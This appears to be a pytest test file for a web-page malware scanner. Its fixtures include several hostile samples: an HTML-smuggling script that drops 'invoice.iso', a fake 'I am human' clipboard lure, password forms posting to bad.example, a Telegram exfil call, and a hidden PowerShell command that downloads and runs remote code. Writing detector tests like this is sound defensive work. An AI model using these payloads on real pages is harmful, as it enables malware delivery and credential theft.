import base64
from pathlib import Path
from urllib.parse import quote

import pytest

from deadduck.plugins.web.page import read
from tests.bench import Bench
from tests.findings import same

HTML = "web/html"
SVG = "web/svg"
LONG = "long enough to be an ordinary page with plenty to read " * 10
SMUGGLER = (
    "<script>var d=atob('%s');var b=new Blob([d]);var a=document.createElement('a');"
    "a.href=URL.createObjectURL(b);a.download='invoice.iso';a.click()</script>"
)


@pytest.fixture
def bench(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Bench:
    return Bench(tmp_path, monkeypatch, "web")


def test_page_parts_and_their_places() -> None:
    source = (
        "<p>One</p>\n<style>x</style><script>\nif (a<b) go('</p>')</script> two <script src=x />"
    )
    page = read(source)
    [script] = page.scripts
    assert source[script.start : script.end] == script.text == "\nif (a<b) go('</p>')"
    assert page.text == "One two"
    assert [source[tag.start : tag.end] for tag in page.tags][:2] == ["<p>", "<style>"]


@pytest.mark.parametrize(
    ("page", "expected"),
    [
        (f"<html><p>{LONG}<a href='https://good.example/a.html'>x</a><script>hi()</script>", {}),
        (SMUGGLER % ("QUJD" * 100), {"Builds a file out of its own text": "high"}),
        (SMUGGLER % "QUJD", {"Builds a file out of its own text": "medium"}),
        (
            "Press Windows + R, then Ctrl + V and Enter<button onclick='copy()'>I am human</button>"
            "<script>function copy(){navigator.clipboard.writeText(make())}</script>",
            {"Copies a command": "high"},
        ),
        (f"{LONG}<script>navigator.clipboard.writeText(this.text)</script>", {}),
        (
            "<form action='https://bad.example/p.php'><input type=password>",
            {"Sends a typed password to bad.example": "medium"},
        ),
        ("<form action='/login'><input type=password>", {"Asks for a password": "low"}),
        (
            "<script>fetch('https://api.telegram.org/bot1:x/sendMessage')</script>",
            {"chat channel": "high"},
        ),
        (
            "<meta http-equiv=refresh content='0; url=https://bad.example/a'>",
            {"Shows almost nothing": "medium"},
        ),
        ("<meta http-equiv=refresh content='0; url=index.html'>", {}),
        (
            "<script>location.href='https://bad.example/a'</script>",
            {"Shows almost nothing": "medium"},
        ),
        (
            "<iframe src='https://bad.example/' width=0 height=0></iframe>",
            {"Loads another website": "medium"},
        ),
        (
            "<iframe src='search-ms:query=a&crumb=location:x'></iframe>",
            {"search-ms: link": "high"},
        ),
        (r"<img src='\\203.0.113.5\a.png'>", {"file on another computer": "high"}),
        ("<img src='file:///C:/a.png'><img src='data:image/png;base64,AAAA'>", {}),
        (
            f"<a download=a.zip href='data:application/zip;base64,{'QUJD' * 20}'>x</a>",
            {"Carries a file": "medium"},
        ),
    ],
)
def test_pages(bench: Bench, page: str, expected: dict[str, str]) -> None:
    same(bench.run(page.encode(), HTML).findings, expected)


@pytest.mark.parametrize(
    ("inside", "expected"),
    [
        ("<path d='M0 0'/><a href='https://good.example/'/>", {}),
        ("<rect onload='draw(1)'/>", {"runs code when opened": "medium"}),
        (
            "<svg:script><![CDATA[window.location.href = make('x')]]></svg:script>",
            {"runs code when opened": "medium", "opens a website by itself": "high"},
        ),
    ],
)
def test_pictures(bench: Bench, inside: str, expected: dict[str, str]) -> None:
    data = f"<svg xmlns='http://www.w3.org/2000/svg'>{inside}</svg>".encode()
    same(bench.run(data, SVG).findings, expected)


def test_what_a_page_hides_comes_out(bench: Bench) -> None:
    hidden = "<html><body><form action='https://bad.example/'>password</form></body></html>"
    other = f"<html>{'other ' * 30}</html>"
    carried = base64.b64encode(other.encode()).decode()
    command = "powershell -w hidden iwr https://bad.example/a|iex"
    report = bench.run(
        (
            f"<script>document.write(unescape('{quote(hidden, safe='')}'))</script>"
            f"<script language=vbscript>x = 1</script>"
            f"<iframe src='data:text/html;base64,{carried}'></iframe>"
            f"<b onclick=\"navigator.clipboard.writeText('{command}')\">x</b>"
        ).encode(),
        HTML,
    )
    assert report.files["hidden-page.html"].decode() == hidden
    assert report.files["carried.html"].decode() == other
    assert report.files["copied-command.cmd"].decode() == command
    assert report.files["script-2.vbs"] == b"x = 1"
    assert "event-handlers.js" in report.files
    same(report.findings, {"Hides the real page": "medium", "Copies a command": "high"})


def test_evidence_in_other_encodings(bench: Bench) -> None:
    page = "\ufeff<p>\u4f60\u597d \U0001f600</p>"
    page += "<form action='https://bad.example/'><input type=password>"
    [finding] = bench.run(page.encode("utf-16-le"), HTML).raw["findings"]
    [place] = finding["evidence"]
    found = page.encode("utf-16-le")[place["start"] :][: place["length"]]
    assert found.decode("utf-16-le") == "<form action='https://bad.example/'>"


def test_damaged_pages_are_answered(bench: Bench) -> None:
    link = f"<a href='data:,%41{LONG}'>"
    page = f"<html><!-- a --><svg><script><![CDATA[{SMUGGLER}]]></script>{link}"
    bench.damage([(page.encode(), HTML), (page.encode("utf-16"), SVG)], times=150)
